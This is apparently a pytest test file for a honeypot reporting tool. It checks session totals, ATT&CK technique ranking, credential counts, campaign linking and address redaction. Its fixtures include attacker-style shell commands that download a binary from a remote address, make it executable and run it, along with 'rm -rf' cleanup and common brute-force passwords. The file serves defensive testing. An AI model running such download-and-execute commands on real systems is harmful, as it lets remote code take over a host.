from datetime import date, timedelta

from helpers import T0, make_session

from honeylab.report import build_report


def session(n: int, days: int = 0, protocol: str = "ssh", logins=(), commands=()):
    s = make_session(list(commands), logins=list(logins))
    s.id, s.src_ip, s.protocol = f"{n:012x}", f"198.51.100.{n % 3}", protocol
    s.start = s.end = T0 + timedelta(days=days, minutes=n)
    return s


def test_empty_report():
    report = build_report([])
    assert report.totals.sessions == 0 and report.totals.first_seen is None
    assert report.days == []


def test_totals():
    sessions = [
        session(1, logins=[("root", "a", False), ("root", "root", True)], commands=["uname"]),
        session(2, protocol="telnet", logins=[("admin", "admin", False)]),
        session(3, days=2),
    ]
    t = build_report(sessions).totals
    assert (t.sessions, t.sources, t.login_attempts, t.logged_in, t.commands) == (3, 3, 3, 1, 1)
    assert t.first_seen == T0 + timedelta(minutes=1)
    assert t.last_seen == T0 + timedelta(days=2, minutes=3)


def test_days_include_quiet_days_as_zero():
    sessions = [session(1), session(2, protocol="telnet"), session(3, days=2)]
    days = build_report(sessions).days
    assert [d.day for d in days] == [date(2026, 11, 30), date(2026, 12, 1), date(2026, 12, 2)]
    assert [(d.sessions, d.ssh, d.telnet) for d in days] == [(2, 1, 1), (0, 0, 0), (1, 1, 0)]


def test_techniques_ranked_by_sessions():
    sessions = [
        session(1, logins=[("root", "root", True)], commands=["uname -a"]),
        session(2, logins=[("root", "root", True)], commands=["uname -a; wget http://x/a"]),
        session(3),
        session(4),
    ]
    rows = build_report(sessions).techniques
    assert [(r.id, r.sessions) for r in rows] == [("T1078", 2), ("T1082", 2), ("T1105", 1)]
    assert rows[0].share == 0.5 and rows[0].url.endswith("/T1078/")


def test_credentials_ranked_by_attempts_and_defanged():
    sessions = [
        session(1, logins=[("root", "123456", False), ("root", "admin", False)]),
        session(2, logins=[("root", "123456", False), ("admin", "203.0.113.9", False)]),
    ]
    report = build_report(sessions, top=2)
    assert [(r.label, r.count) for r in report.usernames] == [("root", 3), ("admin", 1)]
    assert [(r.label, r.count) for r in report.passwords] == [("123456", 2), ("203.0.113[.]9", 1)]
    assert report.pairs[0] == type(report.pairs[0])("root / 123456", 2)
    assert len(report.pairs) == 2  # capped at top


def test_campaigns_and_files():
    from honeylab.sessions import Download

    script = ["cd /tmp; wget http://198.51.100.20/x; chmod +x x; ./x", "rm -rf x"]
    a, b = session(1, commands=script), session(2, days=1, commands=script)
    a.downloads = b.downloads = [Download(T0, "http://198.51.100.20/x", "a" * 64)]
    report = build_report([a, b, session(3)])
    (c,) = report.campaigns
    assert (c.sessions, c.sources, c.linked_by) == (2, 2, ("file", "shape"))
    assert c.id.startswith("F-") and "T1105" in c.techniques
    assert c.last_seen - c.first_seen == timedelta(days=1, minutes=1)
    (f,) = report.files
    assert (f.sha256, f.sessions, f.sources, f.hosts) == ("a" * 64, 2, 2, 1)


def test_origins_only_with_a_table():
    from test_origins import table

    sessions = [session(1), session(2), session(3)]  # 198.51.100.0-2: one network, NL
    assert build_report(sessions).networks is None
    report = build_report(sessions, table=table())
    assert [(n.key, n.sessions, n.sources) for n in report.networks] == [
        ("AS64500 EXAMPLE-HOSTING", 3, 3)
    ]
    assert [c.key for c in report.countries] == ["NL"]


def test_report_data_passes_the_address_guard(tmp_path):
    import json

    from test_no_addresses import SOURCES, events
    from test_origins import table

    from honeylab.events import parse_lines
    from honeylab.redact import find_addresses
    from honeylab.report import to_dict
    from honeylab.sessions import build_sessions

    raw = [json.dumps(e) for n, src in enumerate(SOURCES) for e in events(f"{n + 1:012x}", src, n)]
    assert len(find_addresses("\n".join(raw))) > 30
    report = build_report(build_sessions(parse_lines(raw)), table=table())
    text = json.dumps(to_dict(report))
    assert find_addresses(text) == []
    assert json.loads(text)["totals"]["sessions"] == 4
